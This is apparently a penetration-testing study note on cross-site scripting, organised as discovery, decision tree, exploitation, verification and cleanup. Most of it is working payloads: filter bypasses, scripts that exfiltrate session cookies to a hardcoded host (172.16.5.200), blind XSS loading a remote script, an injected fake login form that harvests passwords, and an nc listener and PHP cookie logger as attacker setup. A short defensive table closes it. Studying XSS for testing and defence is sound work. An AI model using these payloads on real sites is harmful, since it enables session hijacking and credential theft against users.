# 12 — Cross-Site Scripting (XSS)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

> [!TLDR]
> **WHEN:** User input is reflected, stored, or processed by client-side JavaScript without proper sanitization or output encoding.
>
> **FLOW:** IDENTIFY CONTEXT → TEST BASIC PAYLOAD → BYPASS FILTERS (IF BLOCKED) → ESCALATE (Cookie Steal / Phishing / Blind XSS)
>
> **PRIMARY CHECKS:** `<script>`, `<img onerror>`, `<svg onload>`, URL encoding, Burp Intruder, XSStrike
>
> **GOAL:** Execute arbitrary JavaScript in the victim's browser to hijack sessions, harvest credentials, or perform actions on their behalf.

---

## 🎯 OBJECTIVE

Exploit improper input validation and output encoding to inject malicious client-side scripts. Move beyond simple `alert(1)` proofs-of-concept to achieve tangible impact: session hijacking via cookie theft, credential harvesting via injected phishing forms, or persistent access via Blind XSS in admin panels.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# XSStrike (Advanced context-aware detection)
python3 xsstrike.py -u "http://target.com/search?q=test" --crawl

# Burp Suite Professional
# Use active scanning with XSS audit checks enabled
```

## Manual

### Context Identification & Testing

1. **Identify Input Points:** URL parameters (`?q=`), search bars, contact forms, HTTP headers (`User-Agent`, `Referer`), file upload metadata.
2. **Inject Basic Payload:** `<script>alert(1)</script>` or `'"><script>alert(1)</script>`
3. **Analyze Response:** View Page Source. Look for:
   - Exact reflection of the payload.
   - Broken HTML tags (e.g., `value="'"><script>...`).
   - Filtered characters (e.g., `<script>` becomes `&lt;script&gt;`).

### Code Review (Sources & Sinks)

```javascript
// Dangerous Sources (User Input)
document.URL, location.hash, location.search, localStorage, sessionStorage

// Dangerous Sinks (Execution)
document.write(), element.innerHTML, element.outerHTML, eval(), setTimeout(string)
```

> [!CHECK]  
> **Look for:**
> - Reflected input inside `<script>` tags, HTML attributes (`value=""`), or directly in the DOM.
> - DOM-based XSS often uses URL fragments (`#`) which are *never* sent to the server.

---

# 🧭 02 — DECISION TREE

```text
                     INPUT REFLECTED / PROCESSED
                          │
                          ▼
                 What is the HTML Context?
                    │
        ┌───────────┼───────────┬───────────┐
        ▼           ▼           ▼           ▼
    Inside HTML   Inside      Inside      Inside
    (No tags)     Attribute   <script>    Comment
        │           │           │           │
        ▼           ▼           ▼           ▼
    <img onerror> " onfocus=  </script><  --><script>
    <svg onload>  alert(1)>   alert(1)>   <script>
        │           │           │           │
        └───────────┴─────┬─────┴───────────┘
                          ▼
                 Payload Executed? (Alert pops)
                    │           │
                   YES          NO (Filtered/WAF)
                    │           │
                    ▼           ▼
              Escalate Impact  Try Bypasses:
              (Cookie/Phish)   - URL Encoding (%3C)
                    │          - Double Encoding (%253C)
                    │          - Mixed Case (<ScRiPt>)
                    │          - Alternative Tags (<svg>, <body>)
                    ▼
              Verify Exfiltration / Impact
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Basic Execution & Filter Bypass

> [!WHEN]  
> You need to prove execution, but `<script>` tags are blocked or stripped.

### EXPLOIT (Alternative Tags)
```html
<!-- Image onerror -->
<img src=x onerror=alert(1)>
<img src="" onerror=alert(document.cookie)>

<!-- SVG onload -->
<svg onload=alert(1)>
<svg/onload=alert(document.domain)>

<!-- Input autofocus -->
<input autofocus onfocus=alert(1)>

<!-- Iframe -->
<iframe src=javascript:alert(1)>
```

### EXPLOIT (Encoding Bypasses)
```html
<!-- URL Encoding -->
%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E

<!-- Double URL Encoding (if decoded twice) -->
%253Cscript%253Ealert(1)%253C/script%253E

<!-- Mixed Case -->
<ScRiPt>alert(1)</ScRiPt>
```

---

## Attack Vector 2 — Session Hijacking (Cookie Stealing)

> [!WHEN]  
> Session cookies are not marked `HttpOnly`, and you want to take over a user's account.

### EXPLOIT (Stealthy Exfiltration)
```html
<!-- Image loading method (doesn't redirect the victim) -->
<script>
  new Image().src = 'http://172.16.5.200/steal.php?c=' + encodeURIComponent(document.cookie);
</script>
```

### ATTACKER SETUP
```bash
# 1. Start a listener to catch the request
nc -lvnp 80

# OR use a simple PHP logger (index.php):
<?php
  if(isset($_GET['c'])) {
    file_put_contents("cookies.txt", $_SERVER['REMOTE_ADDR'] . " | " . $_GET['c'] . "\n", FILE_APPEND);
  }
?>
php -S 0.0.0.0:80
```

### NEXT
Use a browser extension (e.g., Cookie-Editor) or Firefox DevTools (Storage tab) to inject the stolen cookie and refresh the target page.

---

## Attack Vector 3 — Blind XSS (Admin Panel / Backend)

> [!WHEN]  
> The input is stored and viewed by an administrator (e.g., contact forms, support tickets, User-Agent logs), but you cannot see the rendered page.

### EXPLOIT (Remote Script Loading)
```html
<!-- Field-specific tracking -->
<script src="http://172.16.5.200/contact_form"></script>
```

### ATTACKER SETUP
1. Host `contact_form.js` on your server: !nOTE this works!!!!
   ```javascript
   new Image().src = 'http://172.16.5.200/log.php?data=' + btoa(document.cookie + ' | ' + document.location);
   ```
2. Monitor your server logs for the base64-encoded callback. Decode it to reveal the admin's session or internal URLs.

---

## Attack Vector 4 — Credential Harvesting (Phishing)

> [!WHEN]  
> You want to capture plaintext credentials directly from the victim.

### EXPLOIT (Form Injection)
```html
'><script>
  document.write('<h3>Session Expired. Please login to continue.</h3>');
  document.write('<form action="http://172.16.5.200/harvest.php">');
  document.write('<input type="text" name="user" placeholder="Username">');
  document.write('<input type="password" name="pass" placeholder="Password">');
  document.write('<input type="submit" value="Login">');
  document.write('</form>');
  // Optional: Remove original form to reduce suspicion
  var orig = document.getElementById('login-form');
  if(orig) orig.remove();
</script><!--
```

---

## Attack Vector 5 — DOM-based XSS

> [!WHEN]  
> The payload never reaches the server; it is processed entirely by client-side JavaScript via URL fragments (`#`) or `localStorage`.

### EXPLOIT
```text
# Vulnerable JS: document.getElementById("output").innerHTML = location.hash.substring(1);

# Payload (Note: # is not sent to server)
http://target.com/page.html#<img src=x onerror=alert(1)>
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify Cookie Exfiltration
cat cookies.txt | grep "172.16.5.25"

# Verify Phishing Harvest
cat harvest.txt

# Verify Account Takeover
# Inject cookie in browser -> Navigate to /dashboard -> Check if logged in as victim
```

> [!SUCCESS]  
> The victim's browser executed the payload, and the attacker successfully received the exfiltrated data or credentials.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Stored XSS persists in the database. Blind XSS payloads may trigger repeatedly.

### Action
- If testing Stored XSS, delete the injected comment/profile from the application UI.
- If testing Blind XSS, remove the payload from the contact form/ticket system.
- Clear any test cookies or local storage entries created during the assessment.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
XSS EXPLOITATION
│
├── Identify Context (HTML, Attribute, JS, Comment)
├── Test Basic Payload (<script>, '"><img onerror=...>)
│      └── Blocked? → Try Encoding, Mixed Case, or Alt Tags
│
├── Determine Goal:
│      ├── Proof of Concept → alert(1)
│      ├── Session Hijack → <script>new Image().src='http://IP/?c='+document.cookie</script>
│      ├── Blind XSS → <script src="http://IP/endpoint.js"></script>
│      └── Phishing → document.write('<form action="http://IP/harvest.php">...')
│
└── Verify Exfiltration on Attacker Server
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Payload |
|---|---|
| Basic HTML Context | `<script>alert(1)</script>` |
| Attribute Breakout | `" onfocus=alert(1) autofocus` |
| Script Blocked | `<img src=x onerror=alert(1)>` or `<svg onload=alert(1)>` |
| Cookie Steal | `<script>new Image().src='http://IP/?c='+document.cookie</script>` |
| Blind XSS | `<script src="http://IP/unique_endpoint"></script>` |
| DOM XSS (Hash) | `http://target.com/#<img src=x onerror=alert(1)>` |
| URL Encode `<script>` | `%3Cscript%3Ealert(1)%3C/script%3E` |
| Double URL Encode | `%253Cscript%253Ealert(1)%253C/script%253E` |
| PHP Harvester | `<?php file_put_contents("log.txt", $_GET['c']."\n", FILE_APPEND); ?>` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Reflected/Stored XSS | WAF rules matching `<script>`, `onerror=`, `javascript:` | **Output Encoding:** Use `htmlspecialchars()` or framework-specific auto-escaping (e.g., React, Angular). |
| DOM-based XSS | CSP violations; Static analysis of JS sources/sinks | **Context-aware sanitization:** Use `textContent` instead of `innerHTML`. Validate URLs before assignment. |
| Session Hijacking | Outbound requests to unknown domains with cookie data | **Cookie Flags:** Set `Secure` and `HttpOnly` on all session cookies. |
| General XSS | CSP `report-uri` or `report-to` violations | **Content Security Policy (CSP):** `default-src 'self'; script-src 'self'` |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **XSS is a vulnerability of trust.** The browser trusts the application, and the application trusted the user's input. The context of *where* the input is reflected dictates *how* you must break out of it. Never stop at `alert(1)`; always ask: "What can I do with this execution?" (Steal cookies, phish, keylog, or pivot via Blind XSS).

> [!TLDR]  
> **1. Find Input → 2. Identify Context → 3. Break Out (`'">`) → 4. Execute (`onerror=`) → 5. Escalate (Exfil Cookie/Phish) → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

